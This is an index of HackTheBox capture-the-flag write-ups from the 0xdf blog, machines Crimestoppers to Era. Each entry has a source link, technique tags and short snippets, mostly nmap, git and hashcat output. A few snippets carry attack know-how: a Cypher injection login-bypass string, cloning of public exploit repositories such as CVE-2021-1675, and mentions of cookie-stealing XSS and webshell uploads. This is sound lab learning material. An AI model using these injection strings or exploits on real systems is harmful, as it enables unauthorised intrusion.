- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/06/03/htb-crimestoppers.html
- Techniques indexées : php, php-wrapper, lfi, ida, reverse-engineering
  - `Now, use curl to upload to the site. To do this, we’ll need the session cookie and the CSRF token, and then we’ll need to follow the location that comes back as a http 302:`
  - `# Nmap 7.70 scan initiated Mon Apr 2 16:25:34 2018 as: nmap -sC -sV -oA nmap/initial <IP>`
  - `# Nmap 7.70 scan initiated Mon Apr 2 16:26:18 2018 as: nmap -sT -p- --min-rate 5000 --max-retries 1 -oA nmap/alltcp <IP>`
  - `<input type="text" id="token" name="token" style="display: none" value="f7ab6fe8906a56cc11bc34238be8d1f5efd324c2dceb7f216c512fdea8b17a5e" style="width:355px;" />`
  - `Most references to using curl to upload files show using the`
  - `# Get PHPSESSID and CSRF token from upload page`
  - `"[*] Getting PHPSESSID and CSRF token from /?op=upload"`
  - `./john ~/hackthebox/crimestoppers-<IP>/key3.db.john`

## Cronos
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/04/14/htb-cronos.html
- Techniques indexées : dns, nslookup, zone-transfer, dig, gobuster, vhosts, laravel, searchsploit
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-04-07 21:01 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-04-07 21:02 EDT`
  - `The payload allows me to bypass the login, which presents the next page, Net Tool v0.1:`
  - `To turn that command injection into a shell, I’ll just give it a reverse shell payload:`
  - `shows three open ports, SSH (TCP 22), DNS (TCP/UDP 53) and HTTP (TCP 80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.47 seconds`

## CrossFit
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/03/20/htb-crossfit.html
- Techniques indexées : ftp-tls, openssl, wfuzz, vhosts, gobuster, xss, javascript, xmlhttprequest
  - `To exploit the command injection, I need to put a command injection string into the email field. I could try to do that through the website. That’s handled in by`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-01-22 16:48 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-01-22 16:50 EST`
  - `I first tried to leak a cookie with a payload like:`
  - `I’ll need to send it back to a different port from where I’m hosting this payload using Python HTTP Server (since it won’t accept POSTs or show the body), so I’ll setup`
  - `I’ll upload a webshell over FTP:`
  - `Googling for “mikehaertl/php-shellcommand exploit” shows command injection vulnerabilities:`
  - `found three open TCP ports, FTP (21), SSH (22), and HTTP (80):`

## CrossFitTwo
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/08/14/htb-crossfittwo.html
- Techniques indexées : openbsd, feroxbuster, burp, websocket, sqli, injection, vhosts, unbound
  - `I’ll show two ways to exploit this SQL injection in websockets, first with a Python shell that allows me to easily send injections, and then using`
  - `uid=1005(john) gid=1005(john) groups=1005(john), 20(staff), 1003(sysadmins)`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-06-12 14:30 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-06-12 14:36 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-06-12 14:52 EDT`
  - `To exploit this, I’ll create a Python script to manually read in injections from me at the command line, and then print the result. I’ll use the`
  - `parameter from the request. Now it will send the injection over the websocket with the valid token and the`
  - `set to the request parameter input, and return the debug part (where the injection is). I’ll load the string to an Python object using`

## CTF
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/07/20/htb-ctf.html
- Techniques indexées : ldap, ldap-injection, second-order, second-order-ldap-injection, python-cmd, python, totp, stoken
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-07 20:27 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-07 20:28 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-07 20:29 EST`
  - `Exploit Second Order Ldap Injection`
  - `shows just http (80) and ssh (22):`
  - `nmap/alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Curling
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/03/30/htb-curling.html
- Techniques indexées : joomla, searchsploit, webshell, cron, pspy, curl, suid, cve-2019-7304
  - `Next, after I upload a copy of the exploit, I’ll run it. On completion, it will have added an account dirty_sock, with password dirty_sock, that can sudo.`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-10-29 14:58 EDT`
  - `To get an interactive shell, I’ll just execute a fifo nc shell over the webshell:`
  - `shows just http (80) and ssh (22):`
  - `nmap/alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 10.15 seconds`

## CyberMonday
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/12/02/htb-cybermonday.html
- Techniques indexées : debian, php, laravel, feroxbuster, off-by-slash, nginx, ffuf, git-dumper
  - `uid=1000(john) gid=1000(john) euid=0(root) egid=0(root) groups=0(root),1000(john)`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-11-27 20:14 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-11-27 20:22 EST`
  - `git-dumper http://cybermonday.htb/assets../ git/`
  - `To exploit this, I’ll send one of the POST requests to Burp Repeater and add`
  - `The access token is a JWT.`
  - `Python 3.11.5 (main, Aug 25 2023, 13:19:50) [GCC 11.4.0] on linux`
  - `File "/usr/lib/python3.11/base64.py", line 134, in urlsafe_b64decode`

## Cypher
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/07/26/htb-cypher.html
- Techniques indexées : ubuntu, wappalyzer, feroxbuster, java, java-jar, jadx-gui, command-injection, cypher-injection
  - `A[Website]-->D(<a href='#cypher-injection'>Cypher Injection Login Bypass</a>);`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-03-02 11:59 UTC`
  - `' return h.value as hash UNION return "9948e7baab1783a947c469c4c61e9f4bcce559b0" AS hash LIMIT 1;//`
  - `There’s an unintended path in Cypher that allows for skipping the Cypher injection to bypass the login entirely.`
  - `E-->F(<a href='#rce-poc'>Command Injection in /api/cypher Endpoint</a>)`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Dab
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/02/02/htb-dab.html
- Techniques indexées : flask, python, nginx, wsgi, memcached, bruteforce, hydra, wfuzz
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-10-29 05:49 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-10-29 05:50 EDT`
  - `gives me four ports to look at, ftp, ssh, and two http servers:`
  - `nmap/alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 24.22 seconds`
  - `nmap/scripts <IP>`

## DarkCorp
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/10/18/htb-darkcorp.html
- Techniques indexées : windows, active-directory, debian, subdomain, ffuf, themesberg, feroxbuster, roundcube
  - `File "/home/oxdf/.local/share/uv/tools/impacket/lib/python3.12/site-packages/impacket/winregistry.py", line 185, in __del__`
  - `File "/home/oxdf/.local/share/uv/tools/impacket/lib/python3.12/site-packages/impacket/winregistry.py", line 182, in close`
  - `File "/home/oxdf/.local/share/uv/tools/impacket/lib/python3.12/site-packages/impacket/examples/secretsdump.py", line 360, in close`
  - `File "/home/oxdf/.local/share/uv/tools/impacket/lib/python3.12/site-packages/impacket/smbconnection.py", line 605, in closeFile`
  - `File "/home/oxdf/.local/share/uv/tools/impacket/lib/python3.12/site-packages/impacket/smb3.py", line 1356, in close`
  - `File "/home/oxdf/.local/share/uv/tools/impacket/lib/python3.12/site-packages/impacket/smb3.py", line 473, in sendSMB`
  - `File "/home/oxdf/.local/share/uv/tools/impacket/lib/python3.12/site-packages/impacket/smb3.py", line 442, in signSMB`
  - `File "/home/oxdf/.local/share/uv/tools/impacket/lib/python3.12/site-packages/impacket/crypto.py", line 150, in AES_CMAC`

## DarkZero
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2026/04/04/htb-darkzero.html
- Techniques indexées : mssql, windows, active-directory, netexec, netexec-hosts, assume-breach, bloodhound, netexec-rid-brute
  - `coerce-->relay(<a href='#relay'>Relay with\nRemoved MIC</a>)`
  - `git clone https://github.com/decoder-it/impacket-partial-mic.git`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-03-11 00:49 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-03-11 00:54 UTC`
  - `BloodHound-CE Docker`
  - `A[Shell as svc_sql]-->B(<a href='#get-token'>Steal Token with\nSeImpersonatePrivilege</a>);`
  - `Tunnel-->E(<a href='#get-nt-hash'>ADCS Authenticate\n--> NT Hash</a>)`
  - `F-->runascs(<a href='#shell-with-full-token'>Shell with\nFull Token</a>)`

## Data
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/07/01/htb-data.html
- Techniques indexées : vulnlab, grafana, cve-2021-43798, directory-traversal, file-read, grafana2hashcat, docker, docker-exec
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-06-16 01:04 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-06-16 01:06 UTC`
  - `detects the hash format and cracks the boris hash very quickly:`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `netexec ssh <IP>`
  - `root 1494 0.0 0.1 1226188 3224 ? Sl 01:16 0:00 /snap/docker/1125/bin/docker-proxy -proto tcp -host-ip 0.0.0.0 -host-port 3000 -container-ip <IP> -container-port 3000`
  - `root 1499 0.0 0.1 1153864 3288 ? Sl 01:16 0:00 /snap/docker/1125/bin/docker-proxy -proto tcp -host-ip :: -host-port 3000 -container-ip <IP> -container-port 3000`
  - `finds two open TCP ports, SSH (22) and HTTP (3000):`

## Delegate
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/09/12/htb-delegate.html
- Techniques indexées : vulnlab, windows, active-directory, netexec, netexec-rid-brute, rid-cycle, credentials, bloodhound
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-09-12 10:01 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-09-12 10:02 UTC`
  - `BloodHound-CE Docker`
  - `hashcat N.Thompson.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `. I’ll need to give it the NTLM hash for the computer password I created, “0xdf0xdf.”. I can calculate that in Python:`
  - `Nmap scan report for <IP>`
  - `Read data files from: /usr/bin/../share/nmap`

## Delivery
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/05/22/htb-delivery.html
- Techniques indexées : vhosts, osticket, mattermost, password-reuse, mysql, hashcat, hashcat-rules, oscp-like-v2
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-18 13:26 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-18 13:31 EDT`
  - `found three open TCP ports, SSH (22), HTTP (80), and what looks like a second HTTP server on 8065:`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for delivery.htb (<IP>)`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 11.38 seconds`
  - `scans/nmap-tcpscans <IP>`

## Derailed
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/07/22/htb-derailed.html
- Techniques indexées : ruby, rails, debian, ffuf, idor, xss, wasm, webassembly
  - `Buffer Overflow Filter Bypass`
  - `ssh - Get and set configuration settings for SSH. Didn’t see an obvious way to exploit, but there could be something for sure.`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-07-19 12:41 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-07-19 12:42 EDT`
  - `/opt/ffuf/ffuf`
  - `- a hidden field with a token that changes on each request of the page, acts as a CSRF token.`
  - `I’ll first check if alice’s hash matches the password from git by putting that into a file, and passing it to`
  - `openmediavault-webgui is not allow to SSH (because they are not in the ssh group, as shown`

## Devel
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/03/05/htb-devel.html
- Techniques indexées : webshell, aspx, meterpreter, metasploit, msfvenom, ms11-046, ftp, nishang
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-21 21:22 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-21 21:44 EST`
  - `git clone https://github.com/samratashok/nishang.git`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.44 seconds`
  - `scans/nmap-scripts <IP>`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Developer
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/01/15/htb-developer.html
- Techniques indexées : youtube, feroxbuster, django, python, crypto, dnspy, ps2exe, xls
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-01-12 17:37 EST`
  - `cookie with the output and refreshing, the page hangs for 30 seconds, and then returns an error. That’s RCE.`
  - `found two open TCP ports, SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for developer.htb (<IP>)`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 7.38 seconds`
  - `scans/nmap-tcpscripts <IP>`

## DevOops
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/10/13/htb-devoops.html
- Techniques indexées : xxe, ssh, git, python-pickle, deserialization, rss
  - `git:x:1001:1001:git,,,:/home/git:/bin/bash`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-10-11 16:53 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-10-11 16:54 EDT`
  - `The upload path gives a test API interface to upload files as a development tool, and gives a hint about the file format being xml and what elements are expected.`
  - `"file=@upload.xml;filename=upload.xml"`
  - `./devoops_get.py /home/git/.ssh/id_rsa`
  - `I noticed this with shell access, but this could have just as easily been pulled with what was known pre-shell and with XXE. The upload function announces that the file path is`
  - `shows two ports, ssh and http on port 5000. The host OS is likely Ubuntu, and likely`

## DevVortex
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/04/27/htb-devvortex.html
- Techniques indexées : ubuntu, ffuf, subdomain, joomla, cve-2023-23752, mass-assignment, information-disclosure, joomla-webshell
  - `Searching for “apport-cli 2.20.11 exploit” returns posts about both CVE-2021-3899 and CVE-2023-1326.`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-04-20 05:22 EDT`
  - `Searching for “joomla 4.2.6 exploit”, the first three results are for CVE-2023-23752:`
  - `The following 4 hash-modes match the structure of your input hash:`
  - `Please specify the hash-mode with -m [hash-mode].`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Devzat
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/03/12/htb-devzat.html
- Techniques indexées : ubuntu, vhosts, wfuzz, devzat, feroxbuster, golang, git, source-code
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-10-16 14:31 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-10-14 08:12 EDT`
  - `identified port 8000 as SSH, which matches the instructions from the site. I’ll connect to it with SSH (using`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-10-16 15:14 EDT`
  - `no changes added to commit (use "git add" and/or "git commit -a")`
  - `Command injection is the more useful exploit, so I’ll turn there. Given that I know this line from the source:`
  - `I’ll need to know the format of the JWT token in order to forge it. The link in the GitHub issue points to code in`
  - `Still, the fact that it accepted the token and is just complaining about the user is a really good sign. When I create a token with the username admin, it works:`

## Doctor
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/02/06/htb-doctor.html
- Techniques indexées : splunk, vhosts, flask, payloadsallthethings, ssti, command-injection, injection, adm
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-10-31 15:09 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-10-31 15:14 EDT`
  - `This is looking more like some kind of link validation checker on the server, and it is running curl to do it (not something native inside python like`
  - `It took a bit of playing around with single quotes again, but I got the injection to write an SSH key to the current user, web (which I know from`
  - `git clone https://github.com/cnotin/SplunkWhisperer2.git`
  - `found three open TCP ports, SSH (22), HTTP (80), and HTTPS/Splunk (8089):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`

## Dog
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/07/12/htb-dog.html
- Techniques indexées : ubuntu, backdrop-cms, feroxbuster, source-code, backdrop-plugin, bee, oscp-like-v3
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-02-19 16:11 EST`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-02-19 16:12 EST`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.81 seconds`
  - `22/tcp open ssh OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Down
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/06/17/htb-down.html
- Techniques indexées : vulnlab, ubuntu, feroxbuster, ssrf, ffuf, burp, burp-repeater, curl
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-05-03 04:25 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-05-03 04:26 UTC`
  - `will prevent command injection, but it will not prevent parameter injection. So I can send`
  - `I’ll send a legit request to Burp Repeater, and add my payload:`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.86 seconds`

## Download
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/11/11/htb-download.html
- Techniques indexées : ubuntu, express, cookies, crypto, hamc, sha1, signature, feroxbuster
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-11-06 15:04 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-11-06 16:18 EST`
  - `The upload link gives a form to upload a file:`
  - `also looks like base64, but it doesn’t decode cleanly. If I add a base64 padding byte to it, it does decode:`
  - `hashcat wesley.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`
  - `The following 11 hash-modes match the structure of your input hash:`
  - `Please specify the hash-mode with -m [hash-mode].`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`

## Drive
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/02/17/htb-drive.html
- Techniques indexées : ubuntu, django, idor, feroxbuster, ffuf, gitea, sqlite, sqli
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-02-13 14:56 EST`
  - `will hide results that return HTTP 500, which is what happens when there’s a non-existent id. I’ll also need to include my cookie, which I can grab from Burp.`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `netexec ssh drive.htb`
  - `#gdb.attach(p, """break *0x40229c\nc\n""")`
  - `python sploit.py SSH`
  - `finds two open TCP ports, SSH (22) and HTTP (80), as well as port 3000 filtered:`
  - `Nmap scan report for <IP>`

## Driver
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/02/26/htb-driver.html
- Techniques indexées : windows, feroxbuster, net-ntlmv2, scf, responder, hashcat, crackmapexec, evil-winrm
  - `, which is the exploit that tells MSF to listen on a port for a connection from a payload and handle it. I’ll set the payload and`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-09-09 15:34 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-09-09 15:35 EDT`
  - `$ hashcat tony.hash -m 5600 /usr/share/wordlists/rockyou.txt`
  - `git clone https://github.com/calebstewart/CVE-2021-1675`
  - `Now I can upload the exploit over my WinRM session:`
  - `Info: Uploading /opt/invoke-nightmare/CVE-2021-1675.ps1 to C:\programdata\CVE-2021-1675.ps1`
  - `scans/nmap-alltcp <IP>`

## Dropzone
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/11/03/htb-dropzone.html
- Techniques indexées : xp, tftp, mof, wmi, stuxnet, alternative-data-streams, sysinternals
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-06-23 07:10 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-06-23 07:11 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-06-23 07:12 EDT`
  - `. First, upload nc.exe to`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 67.77 seconds`
  - `Nmap done: 1 IP address (1 host up) scanned in 26.82 seconds`
  - `nmap/tftp <IP>`

## Dump
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/11/04/htb-dump.html
- Techniques indexées : vulnlab, debian, feroxbuster, wildcard-injection, injection, parameter-injection, ffuf, command-injection
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-11-01 09:14 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-11-01 09:15 UTC`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh syn-ack ttl 63`
  - `Read data files from: /usr/bin/../share/nmap`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.95 seconds`
  - `22/tcp open ssh OpenSSH 8.4p1 Debian 5+deb11u5 (protocol 2.0)`

## Dynstr
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/10/16/htb-dynstr.html
- Techniques indexées : dynamic-dns, no-ip, feroxbuster, dnsenum, command-injection, injection, cyberchef, scriptreplay
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-06-13 06:12 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-06-13 06:20 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-06-13 06:26 EDT`
  - `found three open TCP ports, SSH (22), DNS (53), and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 224.94 seconds`

## Dyplesher
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/10/24/htb-dyplesher.html
- Techniques indexées : memcached, gobuster, gogs, git, git-dumper, memcached-binary, memcached-auth, memcached-cli
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-05-27 06:36 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-05-27 06:39 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-05-28 09:31 EDT`
  - `/opt/GitTools/Dumper/gitdumper.sh http://test.dyplesher.htb/.git/ ./git`
  - `no changes added to commit (use "git add" and/or "git commit -a")`
  - `I’ll update the plugin code to try to drop both a webshell and an SSH key:`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## EarlyAccess
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/02/12/htb-earlyaccess.html
- Techniques indexées : wfuzz, vhosts, php, laravel, xss, xss-cookies, python, injection
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-09-05 10:00 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-09-05 10:02 EDT`
  - `The first one is an interesting hint, suggesting to look for SQL injection (or some other kind of injection) in the username:`
  - `If that is processed as HTML, then anyone viewing it will send their cookie to my server in the URL. I’ll start a Python webserver to listen for requests.`
  - `On the hash tool, entering something and pushing Hash at the bottom sends a POST to`
  - `com.docker.compose.config-hash`
  - `finds three open TCP ports, SSH (22), HTTP (80), and HTTPS (443):`
  - `scans/nmap-alltcp <IP>`

## Editor
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/12/06/htb-editor.html
- Techniques indexées : ubuntu, xwiki, ffuf, subdomain, react, wappalyzer, feroxbuster, cve-2025-24893
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-08-09 18:01 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-08-09 18:06 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-08-09 18:13 UTC`
  - `sudo python -m http.server 80`
  - `netexec ssh editor.htb`
  - `And host it on my Python webserver. From Editor, I’ll upload it to`
  - `finds three open TCP ports, SSH (22) and two HTTP (80, 8080):`
  - `Nmap scan report for <IP>`

## Editorial
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/10/19/htb-editorial.html
- Techniques indexées : ubuntu, python, flask, ssrf, feroxbuster, ffuf, burp, burp-repeater
  - `git diff [hash] [hash]`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-06-18 18:15 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-06-18 18:16 EDT`
  - `netexec ssh editorial.htb`
  - `no changes added to commit (use "git add" and/or "git commit -a")`
  - `However, it’s not running that binary. The script is running the Python Git package`
  - `File "/usr/local/lib/python3.10/dist-packages/git/repo/base.py", line 1275, in clone_from`
  - `File "/usr/local/lib/python3.10/dist-packages/git/repo/base.py", line 1194, in _clone`

## Ellingson
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/10/19/htb-ellingson.html
- Techniques indexées : werkzeug, python, flask, debugger, ssh, bash, hashcat, credentials
  - `Python library to create an ssh connection as margo, and then run the overflow. Here’s the script so far:`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-05-31 01:23 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-05-31 01:24 EDT`
  - `reveals ssh (22) and http (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.63 seconds`

## Encoding
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/04/15/htb-encoding.html
- Techniques indexées : php, file-read, lfi, feroxbuster, wfuzz, subdomain, ssrf, filter
  - `Initialized empty Git repository in ~/hackthebox/encoding-<IP>/git-manual/.git/`
  - `git-dumper http://localhost:5000/var/www/image/.git git-dumper/`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-04-09 21:05 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-04-09 21:06 EDT`
  - `from my host. It’s worth trying to see if I can reach it via the website functionality. If I can exploit anything there, that would be a server-side request forgery (SSRF).`
  - `curl http://localhost:5000/var/www/image/.git/config`
  - `Python 3.11.2 (main, Feb 8 2023, 14:49:25) [GCC 11.3.0] on linux`
  - `The intended way to exploit this box was through an SSRF in`

## Enterprise
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/06/16/htb-enterprise.html
- Techniques indexées : docker, ubuntu, debian, wordpress, joomla, wpscan, feroxbuster, wordpress-plugin
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-06-12 14:27 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-06-12 14:28 EDT`
  - `sqlmap identified the following injection point(s) with a total of 297 HTTP(s) requests:`
  - `found four open TCP ports, SSH (22) and HTTP (X):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 26.10 seconds`

## Environment
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/09/06/htb-environment.html
- Techniques indexées : debian, nginx, laravel, php, feroxbuster, laravel-debug, cve-2024-52301, burp
  - `is a vulnerability in unishare/laravel-filemanager in versions before 2.9.1 that can lead to RCE via upload filter bypass:`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-05-05 08:53 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-05-05 08:54 UTC`
  - `I’ll send the upload POST request to Burp Repeater. There are two piece of HTML form data in the body:`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 7.00 seconds`

## Epsilon
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/03/10/htb-epsilon.html
- Techniques indexées : feroxbuster, git, git-dumper, source-code, flask, python, aws, awscli
  - `I’ll send that POST to Burp Repeater and try a simple SSTI payload. It worked:`
  - `finds three open TCP ports, SSH (22), HTTP hosted by Apache (80), and HTTP hosted by Python (5000):`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-03-09 17:58 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-03-09 18:07 UTC`
  - `no changes added to commit (use "git add" and/or "git commit -a")`
  - `seems to have a server-side template injection (SSTI) vulnerability:`
  - `I’ve exploited AWS (and AWS-like interfaces like LocalStack) before on HTB (in`
  - `I’ll also note in the code that the token was taken from the cookie named`

## Era
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/11/29/htb-era.html
- Techniques indexées : ubuntu, ffuf, subdomain, feroxbuster, idor, source-code, php, hashcat
  - `The “Upload Files” page has a form to upload. If I give it an image and upload, it works:`
  - `gcc exploit.c -o exploit`
  - `make libssl-dev openssl git gcc`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-07-27 21:04 UTC`
  - `The following 4 hash-modes match the structure of your input hash:`
  - `Please specify the hash-mode with -m [hash-mode].`
  - `git clone https://github.com/NUAA-WatchDog/linux-elf-binary-signer.git`
